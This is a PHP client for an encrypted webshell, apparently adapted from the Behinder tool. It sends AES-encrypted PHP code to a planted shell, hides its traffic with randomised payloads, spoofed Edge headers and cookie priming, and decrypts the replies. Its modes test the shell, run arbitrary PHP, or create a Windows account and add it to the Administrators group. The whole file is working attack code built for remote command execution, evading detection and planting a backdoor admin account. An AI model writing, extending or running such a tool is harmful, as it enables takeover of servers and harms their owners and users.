<?php
require_once __DIR__ . '/../traffic/browser_headers.php';
// a_round2_form v5（响应加密版）客户端：form 字段 d + 拟真头
// 请求：POST d=urlencode(base64(AES-CBC 零IV)("<随机大小写 create_function>|/*随机注释*/" + code))，拟真 Edge 头组
// 2026-11-23：请求随机化（消灭固定首块/重复 body）+ 前置 GET 建立 Cookie/Referer 上下文 + 响应形态防御
// 用法: php kaba2_php.php pong|adduser|raw <url> [参数]
if ($argc < 3) { fwrite(STDERR, "用法: php kaba2_php.php pong|adduser|raw <url> [参数]\n"); exit(1); }
$mode = $argv[1];
$url = $argv[2];
$key = substr(md5("rebeyond"), 0, 16);
$zeroIV = str_repeat(chr(0), 16);

// ---- 请求随机化：函数名大小写随机 + code 前随机小写注释（消灭固定首块） ----
function rand_fnname() {
    $base = "create_function";
    $out = "";
    for ($i = 0; $i < strlen($base); $i++) {
        $c = $base[$i];
        $out .= mt_rand(0, 1) ? strtoupper($c) : $c;
    }
    return $out;
}
function rand_comment() {
    $al = "abcdefghijklmnopqrstuvwxyz0123456789";
    $n = 4 + mt_rand(0, 8);
    $s = "";
    for ($i = 0; $i < $n; $i++) { $s .= $al[mt_rand(0, strlen($al) - 1)]; }
    return "/*" . $s . "*/";
}
function wrap_code($code) {
    return rand_fnname() . "|" . rand_comment() . $code;
}

// ---- 会话上下文：前置 GET 一次站点根（拿 Set-Cookie + 真实 Referer） ----
$GLOBALS['jar'] = array();
$GLOBALS['referer'] = null;
function prime_context($url) {
    global $jar, $referer;
    $u = parse_url($url);
    $origin = $u['scheme'] . "://" . $u['host'] . (isset($u['port']) ? ":" . $u['port'] : "");
    $hdrs = browser_headers("nav", $origin . "/");
    $ctx = stream_context_create(array("http" => array(
        "method" => "GET",
        "header" => implode("\r\n", $hdrs) . "\r\n",
        "timeout" => 10,
        "ignore_errors" => true,
    )));
    @file_get_contents($origin . "/", false, $ctx);
    $hdr = isset($http_response_header) ? $http_response_header : array();
    foreach ($hdr as $line) {
        if (stripos($line, "Set-Cookie:") === 0) {
            $pair = explode(";", trim(substr($line, 11)), 2)[0];
            if (strpos($pair, "=") !== false) { $jar[] = $pair; }
        }
    }
    $referer = $origin . "/";
}

function send($url, $code, $key, $zeroIV = "") {
    global $jar, $referer;
    $plain = wrap_code($code);
    $enc = base64_encode(openssl_encrypt($plain, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $zeroIV));
    $hdrs = browser_headers("xhr", $url, "application/x-www-form-urlencoded; charset=UTF-8", $referer);
    if (!empty($jar)) { $hdrs[] = "Cookie: " . implode("; ", $jar); }
    $ctx = stream_context_create(array("http" => array(
        "method" => "POST",
        "header" => implode("\r\n", $hdrs) . "\r\n",
        "content" => "d=" . urlencode($enc),
        "timeout" => 20,
        "ignore_errors" => true,
    )));
    return @file_get_contents($url, false, $ctx);
}

function recover($resp, $key, $zeroIV) {
    // 响应形态防御：非空 → JSON 自适应（v6）或纯 hex（v5 及以前）→ 密文校验
    if ($resp === false || $resp === null || trim((string)$resp) === "") {
        fwrite(STDERR, "[FAIL] 空响应（壳未部署/服务未起/被拦截）\n");
        return "";
    }
    $resp = trim((string)$resp);
    $hex = $resp;
    $isV2 = false;
    if (substr($resp, 0, 1) === '{') {   // JSON 响应（v6: ver 缺省；v7: "ver":2）
        if (!preg_match('/"data"\s*:\s*"([0-9a-fA-F]+)"/', $resp, $m)) {
            fwrite(STDERR, "[FAIL] JSON 响应中无 data 字段\n");
            return "";
        }
        $hex = $m[1];
        $isV2 = (bool)preg_match('/"ver"\s*:\s*2/', $resp);
    }
    if (!ctype_xdigit($hex) || strlen($hex) % 2 !== 0) {
        fwrite(STDERR, "[FAIL] 响应非密文形态（len=" . strlen($hex) . "），可能是错误页/拦截页\n");
        return "";
    }
    // ① hex 解码响应 → X
    $X = "";
    for ($i = 0; $i < strlen($hex); $i += 2) {
        $X .= chr(hexdec(substr($hex, $i, 2)));
    }
    if (strlen($X) % 16 !== 0) {
        fwrite(STDERR, "[FAIL] 密文长度非 16 倍数（len=" . strlen($X) . "）\n");
        return "";
    }
    // ② CBC-Enc(X, zeroIV, NoPadding) → t（壳端明文结构）
    $tp = openssl_encrypt($X, "AES-128-CBC", $key, OPENSSL_RAW_DATA | OPENSSL_ZERO_PADDING, $zeroIV);
    if ($isV2) {
        // v7：t = [8B 随机盐][4B 长度头 N][hex(输出)][随机填充]
        if (strlen($tp) < 12) { fwrite(STDERR, "[FAIL] v7 响应过短\n"); return ""; }
        $un = unpack("N", substr($tp, 8, 4));
        $len = $un[1];
        if ($len % 2 !== 0 || 12 + $len > strlen($tp)) {
            fwrite(STDERR, "[FAIL] v7 长度头非法（len=" . $len . "）\n"); return "";
        }
        $hx = substr($tp, 12, $len);
    } else {
        // v6 及以前：从 t 开头逐对扫描，遇第一个非 hex 终止符停止
        $hx = "";
        for ($i = 0; $i < strlen($tp); $i += 2) {
            $pair = substr($tp, $i, 2);
            if (!ctype_xdigit($pair)) { break; }
            $hx .= $pair;
        }
    }
    // ④ hex 解码 bhx(输出) → 输出
    $out = "";
    for ($i = 0; $i < strlen($hx); $i += 2) {
        $out .= chr(hexdec(substr($hx, $i, 2)));
    }
    return $out;
}

// 前置 GET 只做一次（失败静默继续，POST 仍可工作）
prime_context($url);

if ($mode === "pong") {
    $resp = send($url, "echo 'PONGKABA2OK';", $key, $zeroIV);
    $dec = recover($resp, $key, $zeroIV);
    echo "DEC=" . var_export($dec, true) . "\n";
    echo (strpos((string)$dec, "PONGKABA2OK") !== false) ? "[PASS] PHP 响应加密全链通\n" : "[FAIL]\n";
} elseif ($mode === "raw") {
    $resp = send($url, $argv[3] ?? "", $key, $zeroIV);
    echo "DEC=" . var_export(recover($resp, $key, $zeroIV), true) . "\n";
} elseif ($mode === "adduser") {
    $user = $argv[3] ?? "t_a2v4";
    $code = "\$u=new COM('WinNT://.,computer');\$nu=\$u->Create('user','{$user}');"
          . "\$nu->SetPassword('Test1234!');\$nu->SetInfo();"
          . "\$g=new COM('WinNT://./Administrators,group');"
          . "\$g->Add('WinNT://' . getenv('COMPUTERNAME') . '/{$user},user');\$g->SetInfo();"
          . "echo 'USER-CREATED GROUP-ADDED';";
    $resp = send($url, $code, $key, $zeroIV);
    $dec = recover($resp, $key, $zeroIV);
    echo "DEC=" . var_export($dec, true) . "\n";
} else {
    fwrite(STDERR, "未知模式\n"); exit(1);
}
